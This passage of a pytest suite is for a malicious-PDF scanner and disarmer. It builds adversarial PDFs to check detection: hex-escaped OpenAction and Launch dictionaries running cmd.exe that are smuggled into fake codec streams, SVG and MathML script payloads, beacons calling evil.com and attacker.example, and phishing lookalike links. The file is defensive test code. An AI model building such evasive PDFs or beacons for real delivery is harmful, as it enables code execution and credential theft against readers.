    assert "Launch" in smug_m5 and ok_m5 is False and ev_m5 is True

    # 5. WeasyPrint relative domain file:/// leaves, 4-hyphen github.io, MathML alttext, & SVG <set> rejection
    assert is_suspicious_uri("file:///tmp/xml2rfc/www.denic.de") == (False, [])
    assert is_suspicious_uri("file:///tmp/xml2rfc/www.example.com") == (False, [])
    assert is_suspicious_uri("file:///tmp/xml2rfc/ietf.org") == (False, [])
    assert is_suspicious_uri("file:///tmp/tool.com")[0] is True
    assert is_bare_dual_use_hosted_uri("https://deep-multi-modal-learning-lab.github.io/project/") is True
    assert is_bare_dual_use_hosted_uri("https://a-b-c-d.workers.dev/login") is False
    mathml_ok = (
        b'<?xml version="1.0" encoding="utf-8"?>'
        b'<math xmlns="http://www.w3.org/1998/Math/MathML" alttext="\\\\alpha \\\\in S">'
        b"<set><ci>x</ci></set></math>"
    )
    svg_set_bad = (
        b'<?xml version="1.0"?><rfc><artwork type="svg">'
        b'<svg xmlns="http://www.w3.org/2000/svg"><set attributeName="onload" to="alert(1)"/></svg>'
        b"</artwork></rfc>"
    )
    assert _is_valid_passive_companion_payload(mathml_ok, ".xml") is True
    assert _is_valid_passive_companion_payload(svg_set_bad, ".xml") is False

    # 6. Round-7 concrete security cases (MF-7.1..MF-7.4 + alttext scheme guard)
    assert is_allowlisted_uri("https://www.researchgate.net/publication/371234567_Deep_Learning") is True
    for rg_deref in (
        "https://www.researchgate.net/deref/https%3A%2F%2Fmicrosoft-sso-portal.xyz%2Fhome",
        "https://m.researchgate.net/deref/https%3A%2F%2Fmicrosoft-sso-portal.xyz%2Fhome",
        "https://www.researchgate.net/deref/http%3A%2F%2F185.199.108.153%2Fgate",
        "https://researchgate.net/deref/" * 1000 + "https://evil.com",
    ):
        assert is_allowlisted_uri(rg_deref) is False
        assert is_suspicious_uri(rg_deref)[0] is True
    assert is_bare_dual_use_hosted_uri("https://cvpr2024.github.io/paper/") is True
    assert is_bare_dual_use_hosted_uri("https://a-b-c-d-e-f.workers.dev/home") is False
    for pure_num_host in (
        "https://123.github.io/home",
        "https://888.pages.dev/home",
        "https://42.web.app/home",
        "https://1234.github.io/home",
        "https://12345.github.io/home",
    ):
        assert is_bare_dual_use_hosted_uri(pure_num_host) is False
    assert is_suspicious_uri("https://tiny.cc/abc123#paypal-verify-wallet")[0] is True
    for bad_com_path in (
        "file:///C:/Users/victim/Downloads/invoice.2026.com",
        "file:///C:/Users/victim/Downloads/www.microsoft-update.com",
        "file:///C:/tmp/www.update.com",
        "file:///C:/Users/victim/Documents/www.update.com",
        "file:///tmp/www.update.com",
    ):
        assert is_suspicious_uri(bad_com_path)[0] is True
    assert is_suspicious_uri("file:///Users/author/Downloads/ietf_draft.org.") == (False, [])
    mathml_bad_alt = (
        b'<?xml version="1.0"?><math xmlns="http://www.w3.org/1998/Math/MathML" alttext="javascript:alert(1)"/>'
    )
    assert _is_valid_passive_companion_payload(mathml_bad_alt, ".xml") is False
    svg_standalone_ok = (
        b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg">'
        b'<defs><linearGradient id="g1"><stop offset="0%"/></linearGradient></defs>'
        b'<rect width="10" height="10" fill="url(#g1)"/></svg>'
    )
    assert _is_valid_passive_companion_payload(svg_standalone_ok, ".xml") is True
    for bad_svg_xml in (
        b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg">'
        b'<rect width="10" height="10" fill="url(https://attacker.example/beacon.svg#g1)"/></svg>',
        b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg">'
        b'<rect width="10" height="10" style="fill:\\75rl(https://evil.com/beacon)"/></svg>',
        b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg">'
        b'<rect width="10" height="10" style="background-image:image-set(\'https://evil.com/a.png\' 1x)"/></svg>',
        b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg">'
        + b'<rect width="10" height="10" fill="'
        + (b"url(" * 4000)
        + b'"/></svg>',
    ):
        assert _is_valid_passive_companion_payload(bad_svg_xml, ".xml") is False


def test_v4_2_3_policy_fusion_hex_escape_and_passive_uri_hardening(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    from malpdf.cdr.engine import PDFDisarmer
    from malpdf.scanner.ai_explainer import AIThreatExplainer
    from malpdf.scanner.uri_head import URILexicalHeadScorer
    from malpdf.scanner.uri_lexical import is_bare_dual_use_hosted_uri, is_uncorroborated_clean_passive_uri

    explainer = AIThreatExplainer()
    disarmer = PDFDisarmer()
    scorer = URILexicalHeadScorer()

    def build_benign_hex_catalog() -> bytes:
        with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as pdf:
            p0 = pdf.pages[0].obj
            annot = pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Annot,
                    Subtype=pikepdf.Name.Link,
                    Rect=pikepdf.Array([72, 700, 300, 720]),
                    A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String("https://example.com/#41A9b2")),
                )
            )
            p0["/Annots"] = pikepdf.Array([annot])
            pdf.Root["/OpenAction"] = pikepdf.Array([p0, pikepdf.Name.XYZ, None, None, None])
            pdf.Root["/AA"] = pikepdf.Dictionary()
            pdf.Root["/AcroForm"] = pikepdf.Dictionary(Fields=pikepdf.Array([]))
            buf = io.BytesIO()
            pdf.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.disable)
            raw = buf.getvalue()
        raw = raw.replace(b"/OpenAction", b"/#4fpenAction", 1)
        raw = raw.replace(b"/AA", b"/#41A", 1)
        raw = raw.replace(b"/AcroForm", b"/#41croForm", 1)
        return raw

    benign_hex_pdf = build_benign_hex_catalog()
    for eng in engines:
        res = eng.scan_bytes(benign_hex_pdf, explain=True)
        assert res.verdict == "BENIGN"
        assert res.malware_probability < res.decision_threshold
        assert "semantic_verdict_enforcement" not in res.forensic_dossier
        ctx = explainer.build_compact_llm_context(res.to_dict())
        assert ctx["verdict"] == "BENIGN"
        assert ctx["policy_fusion_reasons"] == []

    with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as pdf:
        p0 = pdf.pages[0].obj
        p0["/AA"] = pikepdf.Dictionary()
        widget = pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name.Annot,
                Subtype=pikepdf.Name.Widget,
                Rect=pikepdf.Array([10, 10, 60, 30]),
                XXAA=pikepdf.Dictionary(
                    Fo=pikepdf.Dictionary(
                        S=pikepdf.Name.URI,
                        URI=pikepdf.String("https://docs.google.com/forms/d/fixture/viewform"),
                    )
                ),
            )
        )
        p0["/Annots"] = pikepdf.Array([widget])
        pdf.Root.Pages.Kids = pikepdf.Array([p0, p0])
        pdf.Root.Pages.Count = 2
        buf = io.BytesIO()
        pdf.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.disable)
    dup_kids_attack = buf.getvalue().replace(b"/XXAA", b"/#41A", 1)
    for eng in engines:
        mal_dup = eng.scan_bytes(dup_kids_attack, explain=True)
        assert mal_dup.verdict == "MALICIOUS"
        assert mal_dup.score_source == "neural_calibrated"
        assert "hex_escaped_trigger_evasion" in mal_dup.forensic_dossier["static_evidence_summary"]["reasons"]

    jpeg_with_hash = (
        b"\xff\xd8\xff\xc0\x00\x0b\x08\x00\x01\x00\x01\x01\x01\x11\x00"
        b"\xff\xda\x00\x08\x01\x01\x00\x00\x3f\x00/#33D\x00\xff\xd9"
    )
    with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as pdf:
        blob_st = pdf.make_stream(jpeg_with_hash, Filter=pikepdf.Name.DCTDecode)
        pdf.Root["/AuxBlob"] = pdf.make_indirect(blob_st)
        buf = io.BytesIO()
        pdf.save(buf, object_stream_mode=pikepdf.ObjectStreamMode.disable)
    orphan_benign = buf.getvalue() + b"\n% trailing\n999 0 obj\n<< /Length 4 >>\nstream\ntest\nendstream\nendobj\n"
    for eng in engines:
        ing_ob = eng.ingestion.ingest(orphan_benign)
        assert "3D" not in ing_ob["evasion_unpack_audit"]["hex_escaped_triggers"]

    smug_dict = b" << /#4fpenAction << /S /#4caunch /F (cmd.exe) >> >> "
    jbig2_seg62 = (
        (0).to_bytes(4, "big")
        + bytes([62, 0, 0])
        + len(smug_dict).to_bytes(4, "big")
        + smug_dict
        + (1).to_bytes(4, "big")
        + bytes([51, 0, 0])
        + (0).to_bytes(4, "big")
    )
    jpx_siz = (
        b"\xff\x51\x00\x29\x00\x00"
        + (1).to_bytes(4, "big") * 2
        + (0).to_bytes(4, "big") * 2
        + (1).to_bytes(4, "big") * 2
        + (0).to_bytes(4, "big") * 2
        + (1).to_bytes(2, "big")
        + bytes([0, 1, 1])
    )
    codec_smuggle_cases = (
        (pikepdf.Name.FlateDecode, b"padding" + smug_dict),
        (pikepdf.Name.Crypt, b"padding" + smug_dict),
        (pikepdf.Name.DCTDecode, jpeg_with_hash + smug_dict + b"\xff\xd9"),
        (pikepdf.Name.JBIG2Decode, jbig2_seg62),
        (pikepdf.Name.JPXDecode, b"\xff\x4f" + jpx_siz + smug_dict + b"\xff\xd9"),
    )
    for fake_filter, fake_payload in codec_smuggle_cases:
        use_filter = pikepdf.Name("/FakeCrypt") if fake_filter == pikepdf.Name.Crypt else fake_filter
        with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as pdf_fk:
            fk_st = pdf_fk.make_stream(b"")
            fk_st.write(fake_payload, filter=use_filter)
            pdf_fk.Root["/AuxFake"] = pdf_fk.make_indirect(fk_st)
            bfk = io.BytesIO()
            pdf_fk.save(
                bfk,
                object_stream_mode=pikepdf.ObjectStreamMode.disable,
                stream_decode_level=pikepdf.StreamDecodeLevel.none,
            )
        raw_fk = bfk.getvalue().replace(b"/FakeCrypt", b"/Crypt    ")
        assert smug_dict in raw_fk
        fake_filtered = raw_fk + b"\n999 0 obj\n<< /Length 4 >>\nstream\ntest\nendstream\nendobj\n"
        for eng in engines:
            mal_fk = eng.scan_bytes(fake_filtered, explain=True)
            assert mal_fk.verdict == "MALICIOUS"

    unfiltered_smug = (
        buf.getvalue()
        + b"\n998 0 obj\n<< /Length 70 >>\nstream\n"
        + b"99 0 obj << /#4fpenAction << /S /#4caunch /F (cmd.exe) >> >> endobj\n"
        + b"endstream\nendobj\n"
    )
    for eng in engines:
        mal_unfilt = eng.scan_bytes(unfiltered_smug, explain=True)
        assert mal_unfilt.verdict == "MALICIOUS"
        ctx_m = explainer.build_compact_llm_context(mal_unfilt.to_dict())
        assert ctx_m["policy_fusion_reasons"] == []
        assert "hex_escaped_trigger_evasion" in ctx_m["static_evidence_reasons"]

    def make_flate_contents_pdf(trailing_bytes: bytes) -> bytes:
        with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as pdf:
            c_obj = pdf.pages[0]["/Contents"]
            s0 = c_obj[0] if isinstance(c_obj, pikepdf.Array) else c_obj
            raw_c = s0.read_bytes()
            pdf.pages[0]["/Contents"] = pdf.make_stream(
                zlib.compress(raw_c) + trailing_bytes, Filter=pikepdf.Name.FlateDecode
            )
            b_out = io.BytesIO()
            pdf.save(b_out)
            return b_out.getvalue()

    clean_flate_pad = make_flate_contents_pdf(b"\r\n  \x00\n")
    evil_flate_pad = make_flate_contents_pdf(b"\r\nSMUGGLED_PAYLOAD")
    for eng in engines:
        assert eng.scan_bytes(clean_flate_pad, explain=False).verdict == "BENIGN"
        mal_pad = eng.scan_bytes(evil_flate_pad, explain=True)
        assert mal_pad.verdict == "MALICIOUS"
        assert mal_pad.score_source == "neural_calibrated"
        assert "codec_anomaly" in mal_pad.forensic_dossier["static_evidence_summary"]["reasons"]

    def _extract_pdf_text(raw_pdf: bytes) -> str:
        from pypdf import PdfReader

        reader = PdfReader(io.BytesIO(raw_pdf))
        return "\n".join(page.extract_text() or "" for page in reader.pages).strip()

    clean_links = (
        "https://drstone113-malpdfdetection.hf.space",
        "https://my-portfolio-2026-demo-web-app.vercel.app",
        "https://khang-portfolio-2026-demo.netlify.app/projects",
        "https://backend-api-prod-2026.up.railway.app",
        "https://docs.my-project.dev/guide",
        "https://sub1.sub2.my-project-site.org/path",
        "https://quant-finance.github.io/paper/",
        "https://pdf-spec.github.io/cropbox/",
        "https://java-docs.github.io/applet/",
    )
    assert is_bare_dual_use_hosted_uri("https://drstone113-malpdfdetection.hf.space") is True
    assert is_bare_dual_use_hosted_uri("https://my-portfolio-2026-demo-web-app.vercel.app") is True
    assert is_bare_dual_use_hosted_uri("https://quant-finance.github.io/paper/") is True
    assert is_bare_dual_use_hosted_uri("https://pdf-spec.github.io/cropbox/") is True
    assert is_bare_dual_use_hosted_uri("https://java-docs.github.io/applet/") is True
    assert is_uncorroborated_clean_passive_uri("https://docs.my-project.dev/guide") is True
    assert is_uncorroborated_clean_passive_uri("https://docs.my-project.dev/finance/overview") is True
    assert is_uncorroborated_clean_passive_uri("https://sub1.sub2.my-project-site.org/path") is True
    assert is_bare_dual_use_hosted_uri("https://rnicrosoftcloud.github.io/docs/") is False
    assert is_bare_dual_use_hosted_uri("https://docs.github.io/paypa1portal/overview") is False
    assert is_uncorroborated_clean_passive_uri("https://portal.docs.rnicrosoftcloud.org/view") is False

    with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as pdf:
        orig_pages = len(pdf.pages)
        pdf.pages[0]["/Annots"] = pikepdf.Array(
            [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([72, 700 - i * 16, 320, 714 - i * 16]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String(u)),
                    )
                )
                for i, u in enumerate(clean_links)
            ]
        )
        b_cv = io.BytesIO()
        pdf.save(b_cv)
    cv_pdf = b_cv.getvalue()
    cv_text_before = _extract_pdf_text(cv_pdf)
    assert len(cv_text_before) > 0
    for eng in engines:
        cv_res = eng.scan_bytes(cv_pdf, explain=True)
        assert cv_res.verdict == "BENIGN"
        assert cv_res.malware_probability < cv_res.decision_threshold
    cleaned_cv, cv_audit = disarmer.sanitize_bytes(cv_pdf, file_name="cv.pdf")
    assert cv_audit.is_sanitized is True
    assert len(cleaned_cv) > 0.8 * len(cv_pdf)
    assert cv_audit.sanitized_pages == cv_audit.original_pages == orig_pages
    cv_text_after = _extract_pdf_text(cleaned_cv)
    assert len(cv_text_after) > 0 and cv_text_after == cv_text_before
    with pikepdf.open(io.BytesIO(cleaned_cv)) as p_clean:
        kept_uris = [str(ann["/A"]["/URI"]) for ann in p_clean.pages[0]["/Annots"]]
    assert tuple(kept_uris) == clean_links

    strict_or_gate_links = {
        "https://client-doc-view-2026.gradio.live/review",
        "https://id1.app2.paypai-dispute.org/view",
        "https://n1.n2.malware-loader.biz/fetch",
    }
    malicious_or_gate_links = (
        "https://client-doc-view-2026.gradio.live/review",
        "https://id1.app2.paypai-dispute.org/view",
        "https://id1.app2.rnicrosoft-portal.org/view",
        "https://portal.docs.rnicrosoftcloud.org/view",
        "https://id1.app2.docusing-portal.org/view",
        "https://n1.n2.malware-loader.biz/fetch",
    )
    assert is_bare_dual_use_hosted_uri("https://client-doc-view-2026.gradio.live/review") is False
    for bad_u in malicious_or_gate_links:
        assert is_uncorroborated_clean_passive_uri(bad_u) is False
        scored_bad = scorer.score_pdf_uris([{"raw_uri": bad_u, "source": "annot_uri"}])
        if bad_u in strict_or_gate_links:
            assert scored_bad["tier"] == "or_gate"
        else:
            assert scored_bad["tier"] == "or_gate" or is_suspicious_uri(bad_u)[0] is True
        with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as pdf_m:
            pdf_m.pages[0]["/Annots"] = pikepdf.Array(
                [
                    pdf_m.make_indirect(
                        pikepdf.Dictionary(
                            Type=pikepdf.Name.Annot,
                            Subtype=pikepdf.Name.Link,
                            Rect=pikepdf.Array([72, 700, 300, 720]),
                            A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String(bad_u)),
                        )
                    )
                ]
            )
            bm = io.BytesIO()
            pdf_m.save(bm)
        bad_pdf = bm.getvalue()
        bad_text_before = _extract_pdf_text(bad_pdf)
        assert len(bad_text_before) > 0
        for eng in engines:
            assert eng.scan_bytes(bad_pdf, explain=False).verdict == "MALICIOUS"
        disarmed_bad, bad_audit = disarmer.sanitize_bytes(bad_pdf, file_name="bad_link.pdf")
        assert bad_audit.is_sanitized is True
        assert len(disarmed_bad) > 0.8 * len(bad_pdf)
        assert bad_audit.sanitized_pages == bad_audit.original_pages
        bad_text_after = _extract_pdf_text(disarmed_bad)
        assert len(bad_text_after) > 0 and bad_text_after == bad_text_before
        with pikepdf.open(io.BytesIO(disarmed_bad)) as p_dis:
            rem_annots = list(p_dis.pages[0].get("/Annots") or [])
            assert all("/URI" not in (ann.get("/A") or {}) for ann in rem_annots)


def test_unified_v4_2_maker_checker_adversarial_regressions(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    import hashlib

    from malpdf.scanner.threat_intel import StaticBlocklistProvider

    base_benign = load_real_benign_bytes()

    # Case 1a: phishing /Link /URI + passive /AcroForm/XFA must NOT let xfa_passive mask phishing
    with pikepdf.open(io.BytesIO(base_benign)) as pdf:
        pdf.pages[0]["/Annots"] = pikepdf.Array(
            [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([72, 700, 300, 720]),
                        A=pikepdf.Dictionary(
                            S=pikepdf.Name.URI,
                            URI=pikepdf.String("https://microsoft-login-verify.xyz/signin"),
                        ),
                    )
                )
            ]
        )
        xfa_stream = pdf.make_stream(
            b'<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><template><subform name="f1"/></template></xdp:xdp>'
        )
        pdf.Root.AcroForm = pikepdf.Dictionary(Fields=pikepdf.Array([]), XFA=xfa_stream)
        b1a = io.BytesIO()
        pdf.save(b1a)
    raw_1a = b1a.getvalue()
    for eng in engines:
        r1a = eng.scan_bytes(raw_1a, explain=False)
        assert r1a.verdict == "MALICIOUS"
        assert r1a.score_source == "neural_calibrated"

    # Case 1b: phishing /Link /URI diluted by 4 authoritative doi.org links across >=2 pages
    with pikepdf.open(io.BytesIO(base_benign)) as pdf, pikepdf.open(io.BytesIO(base_benign)) as donor:
        while len(pdf.pages) < 2:
            pdf.pages.extend(donor.pages)
        annots = [
            pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Annot,
                    Subtype=pikepdf.Name.Link,
                    Rect=pikepdf.Array([72, 700, 300, 720]),
                    A=pikepdf.Dictionary(
                        S=pikepdf.Name.URI,
                        URI=pikepdf.String("https://microsoft-login-verify.xyz/signin?user=victim"),
                    ),
                )
            )
        ]
        for idx in range(4):
            annots.append(
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([72, 600 - idx * 25, 300, 620 - idx * 25]),
                        A=pikepdf.Dictionary(
                            S=pikepdf.Name.URI,
                            URI=pikepdf.String(f"https://doi.org/10.1145/3548606.3560{idx}"),
                        ),
                    )
                )
            )
        pdf.pages[0]["/Annots"] = pikepdf.Array(annots)
        b1b = io.BytesIO()
        pdf.save(b1b)
    raw_1b = b1b.getvalue()
    for eng in engines:
        r1b = eng.scan_bytes(raw_1b, explain=False)
        assert r1b.verdict == "MALICIOUS"

    # Case 2: 10-page PDF with /Launch /F (report.pdf#app.exe) must NOT pass passive companion launch check
    def add_hash_exe_launch(pdf: pikepdf.Pdf) -> None:
        pdf.pages[0]["/Annots"] = pikepdf.Array(
            [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([72, 700, 300, 720]),
                        A=pikepdf.Dictionary(
                            S=pikepdf.Name.Launch,
                            F=pikepdf.String("report.pdf#app.exe"),
                        ),
                    )
                )
            ]
        )

    raw_2 = _mutate_benign_pdf(add_hash_exe_launch, min_pages=10)
    for eng in engines:
        assert eng.ingestion.ingest(raw_2)["structural_audit"]["verified_passive_companion_launch"] is False
        r2 = eng.scan_bytes(raw_2, explain=False)
        assert r2.verdict == "MALICIOUS"

    # Case 3: 256 benign doi.org /Link annotations flooding cap before #257 phishing /URI
    with pikepdf.open(io.BytesIO(base_benign)) as pdf:
        flood_annots = [
            pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Annot,
                    Subtype=pikepdf.Name.Link,
                    Rect=pikepdf.Array([10, 10, 30, 20]),
                    A=pikepdf.Dictionary(
                        S=pikepdf.Name.URI,
                        URI=pikepdf.String(f"https://doi.org/10.1000/ref_{idx}"),
                    ),
                )
            )
            for idx in range(256)
        ]
        flood_annots.append(
            pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Annot,
                    Subtype=pikepdf.Name.Link,
                    Rect=pikepdf.Array([72, 700, 300, 720]),
                    A=pikepdf.Dictionary(
                        S=pikepdf.Name.URI,
                        URI=pikepdf.String("https://paypal-security-check.xyz/signin?account=verify"),
                    ),
                )
            )
        )
        pdf.pages[0]["/Annots"] = pikepdf.Array(flood_annots)
        b3 = io.BytesIO()
        pdf.save(b3)
    raw_3 = b3.getvalue()
    for eng in engines:
        r3 = eng.scan_bytes(raw_3, explain=False)
        assert r3.verdict == "MALICIOUS"

    # Case 4: Cyclic /Root/Names/JavaScript /Kids [self] must terminate cleanly without RecursionError
    with pikepdf.open(io.BytesIO(base_benign)) as pdf:
        cyclic_node = pdf.make_indirect(pikepdf.Dictionary())
        cyclic_node["/Kids"] = pikepdf.Array([cyclic_node])
        pdf.Root.Names = pikepdf.Dictionary(JavaScript=cyclic_node)
        b4 = io.BytesIO()
        pdf.save(b4)
    raw_4 = b4.getvalue()
    for eng in engines:
        r4 = eng.scan_bytes(raw_4, explain=False)
        assert r4.prediction_available is True

    # Case 5: Password-locked PDF matching explicit StaticBlocklistProvider SHA-256 must return MALICIOUS
    with pikepdf.open(io.BytesIO(base_benign)) as pdf:
        b5 = io.BytesIO()
        pdf.save(b5, encryption=pikepdf.Encryption(user="secret123", owner="owner123", R=4))
    raw_5 = b5.getvalue()
    sha_5 = hashlib.sha256(raw_5).hexdigest()
    provider = StaticBlocklistProvider(sha256_blocklist={sha_5})
    for eng in engines:
        prev_ti = eng.threat_intel
        eng.threat_intel = provider
        try:
            r5 = eng.scan_bytes(raw_5, explain=False)
            assert r5.verdict == "MALICIOUS"
            assert r5.score_source == "threat_intel_blocklist"
        finally:
            eng.threat_intel = prev_ti

    # Case 6: 256 doi.org links + ML-only OR-gate link (#257) AND 1-page 2x doi.org dilution
    ml_only_or_uri = "https://xq92-m4k1p.top/k81/d/index.php?e=1"
    with pikepdf.open(io.BytesIO(base_benign)) as pdf:
        flood_ml = [
            pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Annot,
                    Subtype=pikepdf.Name.Link,
                    Rect=pikepdf.Array([10, 10, 30, 20]),
                    A=pikepdf.Dictionary(
                        S=pikepdf.Name.URI,
                        URI=pikepdf.String(f"https://doi.org/10.1000/ref_{idx}"),
                    ),
                )
            )
            for idx in range(256)
        ]
        flood_ml.append(
            pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Annot,
                    Subtype=pikepdf.Name.Link,
                    Rect=pikepdf.Array([72, 700, 300, 720]),
                    A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String(ml_only_or_uri)),
                )
            )
        )
        pdf.pages[0]["/Annots"] = pikepdf.Array(flood_ml)
        b6a = io.BytesIO()
        pdf.save(b6a)
    raw_6a = b6a.getvalue()

    with pikepdf.open(io.BytesIO(base_benign)) as pdf:
        pdf.pages[0]["/Annots"] = pikepdf.Array(
            [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([72, 700, 300, 720]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String(ml_only_or_uri)),
                    )
                ),
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([72, 660, 300, 680]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String("https://doi.org/10.1000/ref_0")),
                    )
                ),
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([72, 620, 300, 640]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String("https://doi.org/10.1000/ref_1")),
                    )
                ),
            ]
        )
        b6b = io.BytesIO()
        pdf.save(b6b)
    raw_6b = b6b.getvalue()

    raw_threat = load_real_threat_bytes()
    sha_threat = hashlib.sha256(raw_threat).hexdigest()
    threat_provider = StaticBlocklistProvider(sha256_blocklist={sha_threat})

    for eng in engines:
        assert eng.scan_bytes(raw_6a, explain=False).verdict == "MALICIOUS"
        assert eng.scan_bytes(raw_6b, explain=False).verdict == "MALICIOUS"
        prev_ti = eng.threat_intel
        eng.threat_intel = threat_provider
        try:
            rt = eng.scan_bytes(raw_threat, explain=False)
            assert rt.verdict == "MALICIOUS"
            assert rt.score_source == "threat_intel_blocklist"
            assert rt.forensic_dossier["conformal_analysis"]["score_source"] == "threat_intel_blocklist"
        finally:
            eng.threat_intel = prev_ti


def test_bug048_order_invariant_brand_escalation_and_bounded_uri_allowlist_cache(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    import malpdf.models.v4_graph_numpy as v4np
    import malpdf.scanner.ingestion as ing_mod
    import malpdf.scanner.uri_lexical as ulex_mod

    base_benign = load_real_benign_bytes()

    def _build_link_pdf(n_pages: int, urls: list[str]) -> bytes:
        with pikepdf.open(io.BytesIO(base_benign)) as pdf, pikepdf.open(io.BytesIO(base_benign)) as donor:
            while len(pdf.pages) < n_pages:
                pdf.pages.extend(donor.pages)
            while len(pdf.pages) > n_pages:
                del pdf.pages[-1]
            annots = [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([72, max(20, 700 - (idx % 20) * 20), 300, max(40, 720 - (idx % 20) * 20)]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=pikepdf.String(url)),
                    )
                )
                for idx, url in enumerate(urls)
            ]
            pdf.pages[0]["/Annots"] = pikepdf.Array(annots)
            buf = io.BytesIO()
            pdf.save(buf)
            return buf.getvalue()

    def _sem_vec(eng: MalPDFScannerEngine, raw: bytes) -> list[float]:
        ing = eng.ingestion.ingest(raw)
        ing["uri_ml_analysis"] = eng.uri_head.score_pdf_uris(ing.get("extracted_uris") or ())
        sem_np, _ = v4np.extract_semantic_evidence_v4_np(ing)
        return [float(x) for x in sem_np.reshape(-1)]

    pt_eng = engines[0]

    gov_urls = [
        "https://www.federalregister.gov/documents/2026/01/01/doc-a",
        "https://www.federalregister.gov/documents/2026/01/02/doc-b",
        "https://www.govinfo.gov/content/pkg/FR-2026-01-03/pdf/sample.pdf",
        "https://comments.public-example.net/docket/123",
    ]
    brand_urls = [
        "https://adobe-community.org/docket/item-1",
        "https://adobe-community.org/docket/item-2",
    ]
    docket_brand_first = _build_link_pdf(2, brand_urls + gov_urls)
    docket_brand_last = _build_link_pdf(2, gov_urls + brand_urls)
    sem_first = _sem_vec(pt_eng, docket_brand_first)
    sem_last = _sem_vec(pt_eng, docket_brand_last)
    assert sem_first == sem_last
    assert sem_first[12] == 0.0 and sem_first[13] == 1.0 and sem_first[14] == 0.0

    ing_perm = pt_eng.ingestion.ingest(docket_brand_first)
    uris_orig = [dict(item) for item in (ing_perm.get("extracted_uris") or ()) if isinstance(item, dict)]
    brand_idxs = [
        idx for idx, item in enumerate(uris_orig) if "brand_impersonation_host" in (item.get("reasons") or ())
    ]
    assert brand_idxs and len(uris_orig) >= 5
    non_brand = [item for idx, item in enumerate(uris_orig) if idx not in brand_idxs]
    brand_items = [uris_orig[idx] for idx in brand_idxs]
    perm_first_uris = brand_items + non_brand
    perm_last_uris = non_brand + brand_items
    assert "brand_impersonation_host" in (perm_first_uris[0].get("reasons") or ())
    assert "brand_impersonation_host" in (perm_last_uris[-1].get("reasons") or ())
    ing_pf = {
        **ing_perm,
        "extracted_uris": perm_first_uris,
        "uri_ml_analysis": pt_eng.uri_head.score_pdf_uris(perm_first_uris),
    }
    ing_pl = {
        **ing_perm,
        "extracted_uris": perm_last_uris,
        "uri_ml_analysis": pt_eng.uri_head.score_pdf_uris(perm_last_uris),
    }
    sem_pf, _ = v4np.extract_semantic_evidence_v4_np(ing_pf)
    sem_pl, _ = v4np.extract_semantic_evidence_v4_np(ing_pl)
    assert [float(x) for x in sem_pf.reshape(-1)] == [float(x) for x in sem_pl.reshape(-1)]
    assert float(sem_pf[0, 12]) == 0.0 and float(sem_pf[0, 13]) == 1.0 and float(sem_pf[0, 14]) == 0.0
    for raw_docket in (docket_brand_first, docket_brand_last):
        for eng in engines:
            res = eng.scan_bytes(raw_docket, explain=False)
            assert res.verdict == "BENIGN"
            assert res.forensic_dossier["conformal_analysis"]["conformal_state"] == "CERTIFIED_BENIGN"

    low_auth_2p = _build_link_pdf(
        2,
        [
            "https://rnicrosoftcloud.org/doc",
            "https://www.federalregister.gov/documents/2026/01/01/single",
            "https://neutral-a.example/p1",
            "https://neutral-b.example/p2",
            "https://neutral-c.example/p3",
            "https://neutral-d.example/p4",
        ],
    )
